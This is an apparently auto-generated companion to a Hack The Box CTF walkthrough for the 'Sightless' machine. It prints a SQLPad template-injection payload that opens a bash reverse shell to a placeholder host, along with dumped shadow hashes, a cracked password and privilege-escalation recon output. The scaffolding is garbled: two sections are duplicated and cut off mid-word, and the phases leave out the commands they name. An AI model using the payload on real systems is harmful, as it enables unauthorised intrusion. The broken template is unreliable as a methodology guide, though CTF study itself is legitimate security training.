# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D6DE242E97302564`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Sightless/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Sightless/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon port scan 21/tcp ftp 22/tcp ssh 80/tcp http http://sightless.htb/ Check the services ftp: very sad, we could not use anonymous to login. http: we find other sub-domains sqlpad.sightless.htb, and we did not find anything useful in the main domain.And we successfully find the version of sqlpad sqlpad 6.10.0 Let's check some exploits of that sqlpad up to 6.10.0 Test Endpoint injection Template injection in connection test endpoint leads to RCE in sqlpad/sqlpad Then we just follow the page of exploitation and payload is {{ process.mainModule.require('child_process').exec('/bin/bash -c "bash -i >& /dev/tcp/{target_ip}/443 0>&1"') }} Let's use the john or hashcat to crack them. Then we get the password insaneclownposse Let's use ssh to get the michael shell. 2, shell as root These would be useful for us. 3306 mysql 8080 would be interesting for us. When we try to curl it, we successfu

## Concept

1, Recon port scan 21/tcp ftp 22/tcp ssh 80/tcp http http://sightless.htb/ Check the services ftp: very sad, we could not use anonymous to login. http: we find other sub-domains sqlpad.sightless.htb, and we did not find anything useful in the main domain.And we successfully find the version of sqlpad sqlpad 6.10.0 Let's check some exploits of that sqlpad up to 6.10.0 Test Endpoint injection Template injection in connection test endpoint leads to RCE in sqlpad/sqlpad Then we just follow the page of exploitation and payload is {{ process.mainModule.require('child_process').exec('/bin/bash -c "bash -i >& /dev/tcp/{target_ip}/443 0>&1"') }} Let's use the john or hashcat to crack them. Then we get the password insaneclownposse Let's use ssh to get the michael shell. 2, shell as root These would be useful for us. 3306 mysql 8080 would be interesting for us. When we try to curl it, we successfu

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

curl, python, file, hashcat, john, docker

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** [6.10.1] - 2022-03-13
Secure connection template functionality. This restricts connection template values to fields on user object, preventing the use of arbitrary JavaScript, as it could be leveraged for abuse. (This functionality was, and still is, only available to admin accounts.)
[6.10.0] - 2022-03-11
Add postgres query timeout config
Add default role config for Google Auth
Update dependencies

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** root:$6$jn8fwk6LVJ9IYw30$qwtrfWTITUro8fEJbReUc7nXyx2wwJsnYdZYm9nMQDHP8SYm33uisO9gZ20LGaepC3ch6Bb2z/lEpBM90Ra4b.:19858:0:99999:7:::

michael:$6$mG3Cp2VPGY.FDE8u$KVWVIHzqTzhOSYkzJIpFc2EsgmqvPa.q2Z9bLUU6tlBWaEwuxCDEP9UFHIXNUcF2rBnsaFYuJa6DUh/pL2IJD/:19860:0:99999:7:::

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** sudo -l
[sudo] password for michael: 
Sorry, user michael may not run sudo on sightless.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
netstat -ntlp
tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -                   
tcp        0      0 {target_ip}:53           0.0.0.0:*               LISTEN      -                   
tcp        0      0 127.0.0.1:8080

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
michael@sightless:~$ cat /etc/hosts
127.0.0.1 localhost
{target_ip} sightless
127.0.0.1 sightless.htb sqlpad.sightless.htb admin.sightless.htb

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
/bin/sh -c sleep 110 && /usr/bin/python3 /home/john/automation/administration.py

CMD: UID=1001 PID=1624   | /opt/google/chrome/chrome --type=zygote --no-sandbox --enable-logging --headless --log-level=0 --headless --crashpad-handler-pid=1619 --enable-crash-reporter
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Sightless/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Sightless/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
